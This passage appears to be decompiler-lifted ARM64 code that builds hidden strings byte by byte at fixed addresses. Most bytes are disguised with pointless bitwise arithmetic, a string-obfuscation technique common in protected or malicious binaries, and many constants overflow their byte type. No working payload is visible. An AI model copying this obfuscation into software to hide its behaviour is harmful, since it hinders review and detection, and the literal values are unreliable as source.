    *(uint8_t *)(0x101fa13b0 + 0x35) = 0x7f;  /* 0x1013cd31c */
    *(uint8_t *)(0x101fa13b0 + 0x36) = 0x1111116c;  /* 0x1013cd328 */
    *(uint8_t *)(0x101fa13b0 + 0x37) = 0x78;  /* 0x1013cd33c */
    *(uint8_t *)(0x101fa13b0 + 0x38) = (0x56 & ~ 0x78) | 0x28 ^ 0xe;  /* 0x1013cd360 */
    *(uint8_t *)(0x101fa13b0 + 0x39) = 0x78;  /* 0x1013cd374 */
    *(uint8_t *)(0x101fa13b0 + 0x3a) = 0x42 | (0xbc & ~ 0x72);  /* 0x1013cd394 */
    *(uint8_t *)(0x101fa13b0 + 0x3b) = 0x33;  /* 0x1013cd3a8 */
    *(uint8_t *)(0x101fa13b0 + 0x3c) = (0xd & ~ 0xc1) | 0xc0 ^ 0xfffffff1;  /* 0x1013cd3c4 */
    *(uint8_t *)(0x101fa13b0 + 0x3d) = (0xbe & ~ 0x8e) | 0x0;  /* 0x1013cd3dc */
    *(uint8_t *)(0x101fa13b0 + 0x3e) = 0x78;  /* 0x1013cd3ec */
    *(uint8_t *)(0x101fa13b0 + 0x3f) = 0x25;  /* 0x1013cd3f8 */
    *(uint8_t *)(0x101fa13b0 + 0x40) = 0x6c;  /* 0x1013cd404 */
    *(uint8_t *)(0x101fa13b0 + 0x41) = 0x6c;  /* 0x1013cd410 */
    *(uint8_t *)(0x101fa13b0 + 0x42) = 0x78;  /* 0x1013cd424 */
    *(uint8_t *)(0x101fa13b0 + 0x43) = 0x79;  /* 0x1013cd438 */
    *(uint8_t *)(0x101fa13b0 + 0x44) = 0xbf & (0x47 | ~ 0x3f);  /* 0x1013cd454 */
    *(uint8_t *)(0x101fa13b0 + 0x45) = 0x31;  /* 0x1013cd464 */
    *(uint8_t *)(0x101fa13b0 + 0x46) = 0x34;  /* 0x1013cd474 */
    *(uint8_t *)(0x101fa13b0 + 0x47) = (0xaf & ~ 0x92) | 0x10;  /* 0x1013cd490 */
    *(uint8_t *)(0x101fa13b0 + 0x48) = 0x30;  /* 0x1013cd49c */
    *(uint8_t *)(0x101fa13b0 + 0x49) = 0x78;  /* 0x1013cd4ac */
    *(uint8_t *)(0x101fa13b0 + 0x4a) = (0x31 & ~ 0x14) | 0x4;  /* 0x1013cd4c8 */
    *(uint8_t *)(0x101fa13b0 + 0x4b) = 0x6c;  /* 0x1013cd4d4 */
    *(uint8_t *)(0x101fa13b0 + 0x4c) = 0x6c;  /* 0x1013cd4e4 */
    /* 0x1013cd4f0: bfxil w10, w15, #0, #3 */
    *(uint8_t *)(0x101fa13b0 + 0x4d) = 0x7f;  /* 0x1013cd4f4 */
    *(uint8_t *)(0x101fa13b0 + 0x4e) = 0x20;  /* 0x1013cd500 */
    *(uint8_t *)(0x101fa13b0 + 0x4f) = 0x78;  /* 0x1013cd50c */
    *(uint8_t *)(0x101fa13b0 + 0x50) = 0x31;  /* 0x1013cd51c */
    *(uint8_t *)(0x101fa13b0 + 0x51) = (0x64 & ~ 0x51) | 0x11;  /* 0x1013cd534 */
    *(uint8_t *)(0x101fa13b0 + 0x52) = 0x3d;  /* 0x1013cd548 */
    *(uint8_t *)(0x101fa13b0 + 0x53) = 0x30;  /* 0x1013cd558 */
    *(uint8_t *)(0x101fa13b0 + 0x54) = (0x2 & ~ 0x7a) | 0x78;  /* 0x1013cd570 */
    *(uint8_t *)(0x101fa13b0 + 0x55) = 0x25;  /* 0x1013cd584 */
    *(uint8_t *)(0x101fa13b0 + 0x56) = 0x6c;  /* 0x1013cd594 */
    *(uint8_t *)(0x101fa13b0 + 0x57) = 0xffffffffffffffef;  /* 0x1013cd5a8 */
    *(uint8_t *)(0x101fa13b0 + 0x58) = 0x78;  /* 0x1013cd5b8 */
    *(uint8_t *)(0x101fa13b0 + 0x59) = 0xfd & (0x42 | ~ 0x48);  /* 0x1013cd5d4 */
    *(uint8_t *)(0x101fa13b0 + 0x5a) = 0xdddddd00;  /* 0x1013cd5e0 */
    *(uint8_t *)(0x101fa12f0) = 0xffffffffffffffef;  /* 0x1013cd604 */
    *(uint8_t *)(0x101fa12f0 + 0x1) = (0x63 & ~ 0x10) | 0x10;  /* 0x1013cd618 */
    *(uint8_t *)(0x101fa12f0 + 0x2) = 0x3a;  /* 0x1013cd624 */
    *(uint8_t *)(0x101fa12f0 + 0x3) = 0x20;  /* 0x1013cd634 */
    *(uint8_t *)(0x101fa12f0 + 0x4) = 0x78;  /* 0x1013cd640 */
    *(uint8_t *)(0x101fa12f0 + 0x5) = 0x30;  /* 0x1013cd650 */
    *(uint8_t *)(0x101fa12f0 + 0x6) = 0x3d;  /* 0x1013cd660 */
    *(uint8_t *)(0x101fa12f0 + 0x7) = 0x76;  /* 0x1013cd678 */
    *(uint8_t *)(0x101fa12f0 + 0x8) = 0x78;  /* 0x1013cd688 */
    *(uint8_t *)(0x101fa12f0 + 0x9) = (0xda & ~ 0x83) | 0x1 ^ 0x7c;  /* 0x1013cd6ac */
    *(uint8_t *)(0x101fa12f0 + 0xa) = 0xb7 & (0xcb | ~ 0xa7);  /* 0x1013cd6cc */
    *(uint8_t *)(0x101fa12f0 + 0xb) = (0x3e & ~ 0xaf) | 0x81 ^ 0xfffffffd;  /* 0x1013cd6e8 */
    *(uint8_t *)(0x101fa12f0 + 0xc) = 0x78;  /* 0x1013cd6f8 */
    *(uint8_t *)(0x101fa12f0 + 0xd) = 0x20;  /* 0x1013cd704 */
    *(uint8_t *)(0x101fa12f0 + 0xe) = 0xef & (0x12 | ~ 0x6a);  /* 0x1013cd71c */
    *(uint8_t *)(0x101fa12f0 + 0xf) = 0x31;  /* 0x1013cd730 */
    *(uint8_t *)(0x101fa12f0 + 0x10) = 0x3d;  /* 0x1013cd73c */
    *(uint8_t *)(0x101fa12f0 + 0x11) = 0x7e;  /* 0x1013cd750 */
    *(uint8_t *)(0x101fa12f0 + 0x12) = 0xb7 & (0xc8 | ~ 0xb0);  /* 0x1013cd770 */
    *(uint8_t *)(0x101fa12f0 + 0x13) = 0x25;  /* 0x1013cd77c */
    *(uint8_t *)(0x101fa12f0 + 0x14) = 0x6e;  /* 0x1013cd790 */
    *(uint8_t *)(0x101fa12f0 + 0x15) = 0x6c;  /* 0x1013cd7a0 */
    *(uint8_t *)(0x101fa12f0 + 0x16) = 0x78;  /* 0x1013cd7ac */
    *(uint8_t *)(0x101fa12f0 + 0x17) = (0xa1 & ~ 0x81) | 0x0;  /* 0x1013cd7cc */
    *(uint8_t *)(0x101fa12f0 + 0x18) = 0x78;  /* 0x1013cd7dc */
    *(uint8_t *)(0x101fa12f0 + 0x19) = (0x95 | ~ 0x58) & 0x7a;  /* 0x1013cd7f8 */
    *(uint8_t *)(0x101fa12f0 + 0x1a) = (0xea | ~ 0x28) & 0x3d;  /* 0x1013cd814 */
    *(uint8_t *)(0x101fa12f0 + 0x1b) = 0x34;  /* 0x1013cd82c */
    *(uint8_t *)(0x101fa12f0 + 0x1c) = 0xbf;  /* 0x1013cd848 */
    *(uint8_t *)(0x101fa12f0 + 0x1d) = (0xa & ~ 0x2f) | 0x25;  /* 0x1013cd864 */
    *(uint8_t *)(0x101fa12f0 + 0x1e) = 0x6c;  /* 0x1013cd878 */
    *(uint8_t *)(0x101fa12f0 + 0x1f) = (0xa9 & ~ 0xc5) | 0x44;  /* 0x1013cd88c */
    *(uint8_t *)(0x101fa12f0 + 0x20) = 0x84 | (0x2b & ~ 0xac);  /* 0x1013cd8ac */
    *(uint8_t *)(0x101fa12f0 + 0x21) = 0xffffff20;  /* 0x1013cd8b8 */
    *(uint8_t *)(0x101fa12f0 + 0x22) = 0xffffff78;  /* 0x1013cd8c4 */
    *(uint8_t *)(0x101fa12f0 + 0x23) = 0x4f;  /* 0x1013cd8e0 */
    *(uint8_t *)(0x101fa12f0 + 0x24) = 0x3d;  /* 0x1013cd8f0 */
    *(uint8_t *)(0x101fa12f0 + 0x25) = (0x8e & ~ 0x75) | 0x71 ^ 0xcb;  /* 0x1013cd910 */
    *(uint8_t *)(0x101fa12f0 + 0x26) = 0x78;  /* 0x1013cd91c */
    *(uint8_t *)(0x101fa12f0 + 0x27) = 0x25;  /* 0x1013cd92c */
    *(uint8_t *)(0x101fa12f0 + 0x28) = 0x7d;  /* 0x1013cd940 */
    *(uint8_t *)(0x101fa12f0 + 0x29) = 0x6c;  /* 0x1013cd94c */
    *(uint8_t *)(0x101fa12f0 + 0x2a) = 0x40;  /* 0x1013cd968 */
    *(uint8_t *)(0x101fa12f0 + 0x2b) = 0xe7;  /* 0x1013cd984 */
    *(uint8_t *)(0x101fa12f0 + 0x2c) = 0xcf & (0x35 | ~ 0x4d);  /* 0x1013cd9a4 */
    *(uint8_t *)(0x101fa12f0 + 0x2d) = 0x3e;  /* 0x1013cd9b8 */
    /* 0x1013cd9c8: bfxil w10, w12, #0, #4 */
    *(uint8_t *)(0x101fa12f0 + 0x2e) = 0xc0;  /* 0x1013cd9d0 */
    *(uint8_t *)(0x101fa12f0 + 0x2f) = 0x30;  /* 0x1013cd9e0 */
    *(uint8_t *)(0x101fa12f0 + 0x30) = 0xffffff78;  /* 0x1013cd9ec */
    *(uint8_t *)(0x101fa12f0 + 0x31) = (0x74 & ~ 0x51) | 0x1;  /* 0x1013cda08 */
    *(uint8_t *)(0x101fa12f0 + 0x32) = 0x6c;  /* 0x1013cda18 */
    *(uint8_t *)(0x101fa12f0 + 0x33) = 0x6c;  /* 0x1013cda28 */
    *(uint8_t *)(0x101fa12f0 + 0x34) = 0x7d;  /* 0x1013cda3c */
    *(uint8_t *)(0x101fa12f0 + 0x35) = 0x20;  /* 0x1013cda4c */
    *(uint8_t *)(0x101fa12f0 + 0x36) = 0xffffff78;  /* 0x1013cda58 */
    *(uint8_t *)(0x101fa12f0 + 0x37) = 0xfffffffffffffff7;  /* 0x1013cda6c */
    *(uint8_t *)(0x101fa12f0 + 0x38) = 0x3d;  /* 0x1013cda7c */
    *(uint8_t *)(0x101fa12f0 + 0x39) = 0x38;  /* 0x1013cda94 */
    *(uint8_t *)(0x101fa12f0 + 0x3a) = 0x78;  /* 0x1013cdaa4 */
    *(uint8_t *)(0x101fa12f0 + 0x3b) = 0xc0 | (0x1e & ~ 0xc4);  /* 0x1013cdac0 */
    *(uint8_t *)(0x101fa12f0 + 0x3c) = 0x81 | (0x7a & ~ 0xe9);  /* 0x1013cdae0 */
    *(uint8_t *)(0x101fa12f0 + 0x3d) = 0xdddddd6c;  /* 0x1013cdaec */
    *(uint8_t *)(0x101fa12f0 + 0x3e) = 0x84 | (0x6b & ~ 0xec);  /* 0x1013cdb10 */
    *(uint8_t *)(0x101fa12f0 + 0x3f) = (0x4b & ~ 0xc9) | 0x80 ^ 0xa2;  /* 0x1013cdb2c */
    *(uint8_t *)(0x101fa12f0 + 0x40) = (0x6 & ~ 0x7e) | 0x78;  /* 0x1013cdb44 */
    *(uint8_t *)(0x101fa12f0 + 0x41) = 0x36;  /* 0x1013cdb54 */
    *(uint8_t *)(0x101fa12f0 + 0x42) = 0x3f;  /* 0x1013cdb68 */
    *(uint8_t *)(0x101fa12f0 + 0x43) = 0x70;  /* 0x1013cdb7c */
    *(uint8_t *)(0x101fa12f0 + 0x44) = 0x89;  /* 0x1013cdb94 */
    *(uint8_t *)(0x101fa12f0 + 0x45) = 0x25;  /* 0x1013cdba4 */
    *(uint8_t *)(0x101fa12f0 + 0x46) = 0x6d;  /* 0x1013cdbbc */
    *(uint8_t *)(0x101fa12f0 + 0x47) = 0x11 | (0xca & ~ 0x59);  /* 0x1013cdbd4 */
    *(uint8_t *)(0x101fa12f0 + 0x48) = 0x79;  /* 0x1013cdbe8 */
    *(uint8_t *)(0x101fa12f0 + 0x49) = 0x6b;  /* 0x1013cdbfc */
    *(uint8_t *)(0x101fa12f0 + 0x4a) = 0x66666678;  /* 0x1013cdc08 */
    *(uint8_t *)(0x101fa12f0 + 0x4b) = (0x45 & ~ 0x72) | 0x32;  /* 0x1013cdc2c */
    *(uint8_t *)(0x101fa12f0 + 0x4c) = 0x3d;  /* 0x1013cdc3c */
    *(uint8_t *)(0x101fa12f0 + 0x4d) = (0x97 & ~ 0x7a) | 0x68 ^ 0xdddddddd;  /* 0x1013cdc50 */
    *(uint8_t *)(0x101fa12f0 + 0x4e) = 0xffffff78;  /* 0x1013cdc5c */
    *(uint8_t *)(0x101fa12f0 + 0x4f) = 0x25;  /* 0x1013cdc6c */
    *(uint8_t *)(0x101fa12f0 + 0x50) = 0x95;  /* 0x1013cdc84 */
    *(uint8_t *)(0x101fa12f0 + 0x51) = 0x6c;  /* 0x1013cdc90 */
    *(uint8_t *)(0x101fa12f0 + 0x52) = (0x73 & ~ 0xb) | 0x8;  /* 0x1013cdcac */
    *(uint8_t *)(0x101fa12f0 + 0x53) = 0xf7 & (0x6d | ~ 0x67);  /* 0x1013cdcc8 */
    *(uint8_t *)(0x101fa12f0 + 0x54) = 0x0;  /* 0x1013cdcd8 */
    *(uint8_t *)(0x101fa1510) = 0x25;  /* 0x1013cdcfc */
    *(uint8_t *)(0x101fa1510 + 0x1) = 0x73;  /* 0x1013cdd08 */
    *(uint8_t *)(0x101fa1510 + 0x2) = 0x35;  /* 0x1013cdd1c */
    *(uint8_t *)(0x101fa1510 + 0x3) = (0x62 & ~ 0x67) | 0x5 ^ 0x25;  /* 0x1013cdd3c */
    *(uint8_t *)(0x101fa1510 + 0x4) = 0x7e;  /* 0x1013cdd54 */
    *(uint8_t *)(0x101fa1510 + 0x5) = 0xffffff32;  /* 0x1013cdd60 */
    *(uint8_t *)(0x101fa1510 + 0x6) = 0x3c;  /* 0x1013cdd74 */
    *(uint8_t *)(0x101fa1510 + 0x7) = 0x3d;  /* 0x1013cdd84 */
    *(uint8_t *)(0x101fa1510 + 0x8) = (0x54 & ~ 0x64) | 0x20;  /* 0x1013cddac */
    *(uint8_t *)(0x101fa1510 + 0x9) = 0x78;  /* 0x1013cddc0 */
    *(uint8_t *)(0x101fa1510 + 0xa) = 0x52 | (0x8d & ~ 0x57);  /* 0x1013cddd4 */
    *(uint8_t *)(0x101fa1510 + 0xb) = 0x6c;  /* 0x1013cdde4 */
    *(uint8_t *)(0x101fa1510 + 0xc) = 0x6c;  /* 0x1013cddfc */
    *(uint8_t *)(0x101fa1510 + 0xd) = 0x66666678;  /* 0x1013cde08 */
    *(uint8_t *)(0x101fa1510 + 0xe) = 0x20;  /* 0x1013cde14 */
    *(uint8_t *)(0x101fa1510 + 0xf) = (0x6b & ~ 0x86) | 0x84 ^ 0x95;  /* 0x1013cde24 */
    *(uint8_t *)(0x101fa1510 + 0x10) = (0x4c & ~ 0xf9) | 0xb1 ^ 0xffffff87;  /* 0x1013cde48 */
    *(uint8_t *)(0x101fa1510 + 0x11) = 0x66666635;  /* 0x1013cde54 */
    *(uint8_t *)(0x101fa1510 + 0x12) = (0x2a & ~ 0x17) | 0x15;  /* 0x1013cde70 */
    *(uint8_t *)(0x101fa1510 + 0x13) = 0xb7;  /* 0x1013cde88 */
    *(uint8_t *)(0x101fa1510 + 0x14) = 0x78;  /* 0x1013cde94 */
    *(uint8_t *)(0x101fa1510 + 0x15) = 0x25;  /* 0x1013cde9c */
    *(uint8_t *)(0x101fa1510 + 0x16) = 0x6c;  /* 0x1013cdeb0 */
    *(uint8_t *)(0x101fa1510 + 0x17) = 0x6c;  /* 0x1013cdebc */
    *(uint8_t *)(0x101fa1510 + 0x18) = 0xef & (0x16 | ~ 0x6e);  /* 0x1013cdedc */
    *(uint8_t *)(0x101fa1510 + 0x19) = 0x20;  /* 0x1013cdef4 */
    *(uint8_t *)(0x101fa1510 + 0x1a) = 0x81 | (0xe & ~ 0x89);  /* 0x1013cdf10 */
    *(uint8_t *)(0x101fa1510 + 0x1b) = 0x9 | (0xd4 & ~ 0x19);  /* 0x1013cdf24 */
    *(uint8_t *)(0x101fa1510 + 0x1c) = 0x36;  /* 0x1013cdf34 */
    *(uint8_t *)(0x101fa1510 + 0x1d) = (0xad & ~ 0x90) | 0x10;  /* 0x1013cdf54 */
    *(uint8_t *)(0x101fa1510 + 0x1e) = (0x69 & ~ 0x59) | 0x10;  /* 0x1013cdf70 */
    *(uint8_t *)(0x101fa1510 + 0x1f) = 0x78;  /* 0x1013cdf88 */
    *(uint8_t *)(0x101fa1510 + 0x20) = (0xc2 & ~ 0xe7) | 0x25;  /* 0x1013cdf98 */
    *(uint8_t *)(0x101fa1510 + 0x21) = 0x6c;  /* 0x1013cdfa8 */
    *(uint8_t *)(0x101fa1510 + 0x22) = 0x2 | (0xd1 & ~ 0x42);  /* 0x1013cdfc8 */
    *(uint8_t *)(0x101fa1510 + 0x23) = (0xd3 & ~ 0xab) | 0x28;  /* 0x1013cdfe0 */
    *(uint8_t *)(0x101fa1510 + 0x24) = 0x28;  /* 0x1013cdff4 */
    *(uint8_t *)(0x101fa1510 + 0x25) = 0x7c;  /* 0x1013ce008 */
    *(uint8_t *)(0x101fa1510 + 0x26) = 0xcd & (0xb7 | ~ 0x85);  /* 0x1013ce030 */
    *(uint8_t *)(0x101fa1510 + 0x27) = 0x77;  /* 0x1013ce044 */
    *(uint8_t *)(0x101fa1510 + 0x28) = (0x24 & ~ 0x19) | 0x19;  /* 0x1013ce054 */
    *(uint8_t *)(0x101fa1510 + 0x29) = 0xfffffffffffffff1;  /* 0x1013ce068 */
    *(uint8_t *)(0x101fa1510 + 0x2a) = 0x78;  /* 0x1013ce074 */
    *(uint8_t *)(0x101fa1510 + 0x2b) = 0xffffff25;  /* 0x1013ce080 */
    *(uint8_t *)(0x101fa1510 + 0x2c) = 0x7d;  /* 0x1013ce09c */
    *(uint8_t *)(0x101fa1510 + 0x2d) = 0x7c;  /* 0x1013ce0b0 */
    *(uint8_t *)(0x101fa1510 + 0x2e) = 0x78;  /* 0x1013ce0c4 */
    *(uint8_t *)(0x101fa1510 + 0x2f) = (0xb5 & ~ 0x95) | 0x0;  /* 0x1013ce0d4 */
    *(uint8_t *)(0x101fa1510 + 0x30) = 0x78;  /* 0x1013ce0e4 */
    *(uint8_t *)(0x101fa1510 + 0x31) = 0x7a;  /* 0x1013ce0f8 */
    *(uint8_t *)(0x101fa1510 + 0x32) = (0x59 & ~ 0x61) | 0x20;  /* 0x1013ce114 */
    *(uint8_t *)(0x101fa1510 + 0x33) = 0xa4;  /* 0x1013ce12c */
    *(uint8_t *)(0x101fa1510 + 0x34) = 0x3d;  /* 0x1013ce144 */
    *(uint8_t *)(0x101fa1510 + 0x35) = 0xffffff78;  /* 0x1013ce150 */
    *(uint8_t *)(0x101fa1510 + 0x36) = 0x25;  /* 0x1013ce164 */
    *(uint8_t *)(0x101fa1510 + 0x37) = 0x7e;  /* 0x1013ce17c */
    *(uint8_t *)(0x101fa1510 + 0x38) = 0x6c;  /* 0x1013ce188 */
    *(uint8_t *)(0x101fa1510 + 0x39) = 0x7f;  /* 0x1013ce1a0 */
    *(uint8_t *)(0x101fa1510 + 0x3a) = (0x58 & ~ 0x52) | 0x2;  /* 0x1013ce1cc */
    *(uint8_t *)(0x101fa1510 + 0x3b) = 0x3a;  /* 0x1013ce1ec */
    *(uint8_t *)(0x101fa1180) = 0xffffffe4;  /* 0x1013ce208 */
    *(uint8_t *)(0x101fa1180 + 0x1) = 0x82;  /* 0x1013ce218 */
    *(uint8_t *)(0x101fa1180 + 0x2) = 0x3a;  /* 0x1013ce224 */
    *(uint8_t *)(0x101fa1180 + 0x3) = (0xa & ~ 0x22) | 0x20 ^ 0x8;  /* 0x1013ce240 */
    *(uint8_t *)(0x101fa1180 + 0x4) = 0xffffff65;  /* 0x1013ce24c */
    *(uint8_t *)(0x101fa1180 + 0x5) = 0x78;  /* 0x1013ce25c */
    *(uint8_t *)(0x101fa1180 + 0x6) = 0x9d & (0xf2 | ~ 0x91);  /* 0x1013ce278 */
    *(uint8_t *)(0x101fa1180 + 0x7) = 0x65;  /* 0x1013ce284 */
    *(uint8_t *)(0x101fa1180 + 0x8) = 0x70;  /* 0x1013ce294 */
    *(uint8_t *)(0x101fa1180 + 0x9) = 0x74;  /* 0x1013ce2a4 */
    *(uint8_t *)(0x101fa1180 + 0xa) = 0x69;  /* 0x1013ce2b4 */
    *(uint8_t *)(0x101fa1180 + 0xb) = 0x6f;  /* 0x1013ce2cc */
    *(uint8_t *)(0x101fa1180 + 0xc) = (0xd4 & ~ 0xb) | 0xb ^ 0xb1;  /* 0x1013ce2e0 */
    *(uint8_t *)(0x101fa1180 + 0xd) = 0xcccccc3d;  /* 0x1013ce2ec */
    *(uint8_t *)(0x101fa1180 + 0xe) = 0x32;  /* 0x1013ce300 */
    *(uint8_t *)(0x101fa1180 + 0xf) = (0xd6 & ~ 0xae) | 0x28;  /* 0x1013ce31c */
    *(uint8_t *)(0x101fa1180 + 0x10) = 0x25;  /* 0x1013ce32c */
    *(uint8_t *)(0x101fa1180 + 0x11) = (0xb & ~ 0x73) | 0x70;  /* 0x1013ce348 */
    *(uint8_t *)(0x101fa1180 + 0x12) = 0x20;  /* 0x1013ce354 */
    *(uint8_t *)(0x101fa1180 + 0x13) = 0x63;  /* 0x1013ce35c */
    *(uint8_t *)(0x101fa1180 + 0x14) = 0xffffff6f;  /* 0x1013ce368 */
    *(uint8_t *)(0x101fa1180 + 0x15) = 0x64;  /* 0x1013ce384 */
    *(uint8_t *)(0x101fa1180 + 0x16) = 0x65;  /* 0x1013ce390 */
    *(uint8_t *)(0x101fa1180 + 0x17) = 0x3f;  /* 0x1013ce3a8 */
    *(uint8_t *)(0x101fa1180 + 0x18) = (0x6d & ~ 0x36) | 0x12;  /* 0x1013ce3b8 */
    *(uint8_t *)(0x101fa1180 + 0x19) = 0x30;  /* 0x1013ce3c8 */
    *(uint8_t *)(0x101fa1180 + 0x1a) = 0x1 | (0x86 & ~ 0x1);  /* 0x1013ce3ec */
    *(uint8_t *)(0x101fa1180 + 0x1b) = 0x25;  /* 0x1013ce3fc */
    *(uint8_t *)(0x101fa1180 + 0x1c) = 0x6c;  /* 0x1013ce40c */
    *(uint8_t *)(0x101fa1180 + 0x1d) = 0x6c;  /* 0x1013ce418 */
    *(uint8_t *)(0x101fa1180 + 0x1e) = 0x78;  /* 0x1013ce434 */
    *(uint8_t *)(0x101fa1180 + 0x1f) = 0x20;  /* 0x1013ce440 */
    *(uint8_t *)(0x101fa1180 + 0x20) = (0x71 | ~ 0xbe) & 0xbe;  /* 0x1013ce450 */
    *(uint8_t *)(0x101fa1180 + 0x21) = 0x78;  /* 0x1013ce464 */
    *(uint8_t *)(0x101fa1180 + 0x22) = (0x19 & ~ 0x8) | 0x0 ^ 0x34;  /* 0x1013ce488 */
    *(uint8_t *)(0x101fa1180 + 0x23) = 0x6c;  /* 0x1013ce494 */
    *(uint8_t *)(0x101fa1180 + 0x24) = 0x6d;  /* 0x1013ce4ac */
    *(uint8_t *)(0x101fa1180 + 0x25) = (0xcd & ~ 0xb5) | 0x30;  /* 0x1013ce4c8 */
    *(uint8_t *)(0x101fa1180 + 0x26) = 0x7d;  /* 0x1013ce4dc */
    *(uint8_t *)(0x101fa1180 + 0x27) = 0x58 | (0xa7 & ~ 0x78);  /* 0x1013ce4fc */
    *(uint8_t *)(0x101fa1180 + 0x28) = 0x74;  /* 0x1013ce508 */
    *(uint8_t *)(0x101fa1180 + 0x29) = 0x7c;  /* 0x1013ce51c */
    *(uint8_t *)(0x101fa1180 + 0x2a) = 0x73;  /* 0x1013ce534 */
    *(uint8_t *)(0x101fa1180 + 0x2b) = 0x67;  /* 0x1013ce548 */
    *(uint8_t *)(0x101fa1180 + 0x2c) = 0x61;  /* 0x1013ce558 */
    *(uint8_t *)(0x101fa1180 + 0x2d) = 0x64;  /* 0x1013ce564 */
    *(uint8_t *)(0x101fa1180 + 0x2e) = (0x9b & ~ 0xa6) | 0x24;  /* 0x1013ce58c */
    *(uint8_t *)(0x101fa1180 + 0x2f) = 0x7f;  /* 0x1013ce59c */
    *(uint8_t *)(0x101fa1180 + 0x30) = 0x87 & (0xfa | ~ 0x82);  /* 0x1013ce5b0 */
    *(uint8_t *)(0x101fa1180 + 0x31) = 0x25;  /* 0x1013ce5bc */
    *(uint8_t *)(0x101fa1180 + 0x32) = (0x16 & ~ 0xdc) | 0xc8 ^ 0xa6;  /* 0x1013ce5d4 */
    *(uint8_t *)(0x101fa1180 + 0x33) = (0x47 & ~ 0x2b) | 0x28;  /* 0x1013ce5f0 */
    *(uint8_t *)(0x101fa1180 + 0x34) = 0x7c;  /* 0x1013ce604 */
    *(uint8_t *)(0x101fa1180 + 0x35) = 0x20;  /* 0x1013ce610 */
    *(uint8_t *)(0x101fa1180 + 0x36) = (0x7a & ~ 0x1c) | 0x4;  /* 0x1013ce62c */
    *(uint8_t *)(0x101fa1180 + 0x37) = (0xca & ~ 0xc5) | 0x5 ^ 0x66666666;  /* 0x1013ce64c */
    *(uint8_t *)(0x101fa1180 + 0x38) = 0x73;  /* 0x1013ce660 */
    *(uint8_t *)(0x101fa1180 + 0x39) = 0x73;  /* 0x1013ce66c */
    *(uint8_t *)(0x101fa1180 + 0x3a) = 0x74;  /* 0x1013ce67c */
    *(uint8_t *)(0x101fa1180 + 0x3b) = 0x5f;  /* 0x1013ce688 */
    *(uint8_t *)(0x101fa1180 + 0x3c) = 0x75;  /* 0x1013ce6a0 */
    *(uint8_t *)(0x101fa1180 + 0x3d) = 0x90 | (0x28 & ~ 0xb8);  /* 0x1013ce6c0 */
    *(uint8_t *)(0x101fa1180 + 0x3e) = 0x72;  /* 0x1013ce6d0 */
    *(uint8_t *)(0x101fa1180 + 0x3f) = 0x74;  /* 0x1013ce6e8 */
    *(uint8_t *)(0x101fa1180 + 0x40) = 0x3d;  /* 0x1013ce6f4 */
    *(uint8_t *)(0x101fa1180 + 0x41) = (0x7b & ~ 0xe1) | 0x80 ^ 0xaaaaaaaa;  /* 0x1013ce710 */
    *(uint8_t *)(0x101fa1180 + 0x42) = 0x2 | (0x85 & ~ 0x2);  /* 0x1013ce72c */
    *(uint8_t *)(0x101fa1180 + 0x43) = 0x25;  /* 0x1013ce73c */
    *(uint8_t *)(0x101fa1180 + 0x44) = 0x6c;  /* 0x1013ce748 */
    *(uint8_t *)(0x101fa1180 + 0x45) = 0x6c;  /* 0x1013ce754 */
    *(uint8_t *)(0x101fa1180 + 0x46) = 0xffffffffffffffff;  /* 0x1013ce768 */
    *(uint8_t *)(0x101fa1180 + 0x47) = 0xa;  /* 0x1013ce774 */
    *(uint8_t *)(0x101fa1180 + 0x48) = (0xa7 & ~ 0xa7) | 0x0;  /* 0x1013ce790 */
    *(uint8_t *)(0x101fa1110) = 0x6f;  /* 0x1013ce7b4 */
    *(uint8_t *)(0x101fa1110 + 0x1) = 0x77;  /* 0x1013ce7c8 */
    *(uint8_t *)(0x101fa1110 + 0x2) = 0x69;  /* 0x1013ce7d8 */
    *(uint8_t *)(0x101fa1110 + 0x3) = 0x67;  /* 0x1013ce7e4 */
    *(uint8_t *)(0x101fa1110 + 0x4) = 0x69;  /* 0x1013ce7f4 */
    *(uint8_t *)(0x101fa1110 + 0x5) = 0x6e;  /* 0x1013ce804 */
    *(uint8_t *)(0x101fa1110 + 0x6) = 0x6b;  /* 0x1013ce81c */
    *(uint8_t *)(0x101fa1110 + 0x7) = 0x6c;  /* 0x1013ce834 */
    *(uint8_t *)(0x101fa1110 + 0x8) = 0x2d;  /* 0x1013ce844 */
    *(uint8_t *)(0x101fa1110 + 0x9) = 0x81;  /* 0x1013ce85c */
    *(uint8_t *)(0x101fa1110 + 0xa) = 0x93 | (0x48 & ~ 0xdb);  /* 0x1013ce870 */
    *(uint8_t *)(0x101fa1110 + 0xb) = 0x61;  /* 0x1013ce880 */
    *(uint64_t *)(frame + 0x128) = 0x3;  /* 0x1013ce888 */
    *(uint8_t *)(0x101fa0f50) = 0x70;  /* 0x1013ce8a8 */
    *(uint8_t *)(0x101fa0f50 + 0x1) = (0xe8 & ~ 0xdd) | 0x15 ^ 0x47;  /* 0x1013ce8c8 */
    *(uint8_t *)(0x101fa0f50 + 0x2) = (0x43 & ~ 0x2c) | 0x2c;  /* 0x1013ce8e0 */
    *(uint8_t *)(0x101fa0f50 + 0x3) = 0x62;  /* 0x1013ce8f0 */
    *(uint8_t *)(0x101fa0f50 + 0x4) = 0x65;  /* 0x1013ce8fc */
    *(uint8_t *)(0x101fa0f50 + 0x5) = 0xffffffffffffffba;  /* 0x1013ce910 */
    *(uint8_t *)(0x101fa0f50 + 0x6) = 0x20;  /* 0x1013ce920 */
    *(uint8_t *)(0x101fa0f50 + 0x7) = 0x72;  /* 0x1013ce930 */
    *(uint8_t *)(0x101fa0f50 + 0x8) = 0x65;  /* 0x1013ce940 */
    *(uint8_t *)(0x101fa0f50 + 0x9) = (0x79 & ~ 0x9) | 0x0;  /* 0x1013ce954 */
    *(uint8_t *)(0x101fa0f50 + 0xa) = (0x26 & ~ 0xc6) | 0xc0 ^ 0x8c;  /* 0x1013ce974 */
    *(uint8_t *)(0x101fa0f50 + 0xb) = 0x79;  /* 0x1013ce984 */
    *(uint8_t *)(0x101fa0f50 + 0xc) = 0x5f;  /* 0x1013ce99c */
    *(uint8_t *)(0x101fa0f50 + 0xd) = (0xbd & ~ 0x81) | 0x0 ^ 0x53;  /* 0x1013ce9c0 */
    *(uint8_t *)(0x101fa0f50 + 0xe) = 0x7a;  /* 0x1013ce9d4 */
    *(uint8_t *)(0x101fa0f50 + 0xf) = 0x7f;  /* 0x1013ce9f0 */
    *(uint8_t *)(0x101fa0f50 + 0x10) = (0x5d & ~ 0x3a) | 0x22;  /* 0x1013cea0c */
    *(uint8_t *)(0x101fa0f50 + 0x11) = 0xf6 & (0x19 | ~ 0x70);  /* 0x1013cea1c */
